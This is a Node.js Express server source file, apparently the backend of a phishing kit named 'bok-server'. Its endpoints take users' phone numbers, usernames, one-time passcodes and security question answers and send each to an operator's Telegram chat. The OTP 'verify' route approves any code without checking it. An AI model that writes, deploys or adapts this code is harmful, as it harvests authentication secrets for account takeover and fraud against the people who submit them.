const express = require("express");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 8080;

app.use(cors());
app.use(express.json());

const BOT_TOKEN = process.env.BOT_TOKEN || process.env.TELEGRAM_BOT_TOKEN || "";
const CHAT_ID = process.env.CHAT_ID || process.env.TELEGRAM_CHAT_ID || "";

async function sendTelegramMessage(text) {
  if (!BOT_TOKEN || !CHAT_ID) {
    throw new Error("Telegram bot configuration is missing");
  }

  const response = await fetch(
    `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
    {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text,
      }),
    }
  );

  const data = await response.json();
  if (!response.ok || !data.ok) {
    throw new Error(data.description || "Failed to send Telegram message");
  }
  return data;
}

app.get("/", (req, res) => {
  res.status(200).json({
    ok: true,
    service: "bok-server",
    healthEndpoint: "/api/health",
  });
});

app.get("/api/health", (req, res) => {
  res.status(200).json({
    ok: true,
    service: "bok-server",
    botConfigured: Boolean(BOT_TOKEN && CHAT_ID),
  });
});

app.post("/api/request-otp", async (req, res) => {
  try {
    const { phone, username, sessionId } = req.body || {};
    await sendTelegramMessage(
      `OTP Request | user=${username || "-"} | phone=${phone || "-"} | session=${sessionId || "-"}`
    );
    res.status(200).json({ ok: true, message: "OTP request sent" });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.post("/api/verify-otp", async (req, res) => {
  try {
    const { otp, sessionId } = req.body || {};
    await sendTelegramMessage(
      `OTP Verify | session=${sessionId || "-"} | code=${otp || "-"}`
    );
    res.status(200).json({ ok: true, verified: true });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.post("/security-question", async (req, res) => {
  try {
    const { question, answer, sessionId } = req.body || {};
    await sendTelegramMessage(
      `Security Question | session=${sessionId || "-"} | q=${question || "-"} | a=${answer || "-"}`
    );
    res.status(200).json({ ok: true, saved: true });
  } catch (err) {
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.use((req, res) => {
  res.status(404).json({
    ok: false,
    error: "Not Found",
    path: req.originalUrl,
  });
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`bok-server listening on port ${PORT}`);
});
